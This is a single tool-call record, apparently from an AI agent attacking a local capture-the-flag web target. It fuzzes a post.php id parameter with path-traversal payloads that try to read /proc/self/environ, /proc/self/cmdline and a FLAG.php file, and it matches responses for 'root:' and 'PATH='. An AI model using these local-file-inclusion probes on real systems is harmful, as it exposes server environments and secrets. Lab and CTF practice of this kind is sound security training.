# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":10,"regexp-match":"Post not found|FLAG\\{|root:|PATH=|pwd|APACHE","url":"http://127.0.0.1:32875/post.php?id={{params(path)}}","variables":{"path":["/proc/self/environ","../proc/self/environ","../../proc/self/environ","../../../proc/self/environ","/proc/self/cmdline","/proc/self/cwd/FLAG.php","/proc/version","../../proc/self/environ/FLAG.php"]}},"identifier":"lfi_proc_environ_probe"}
```

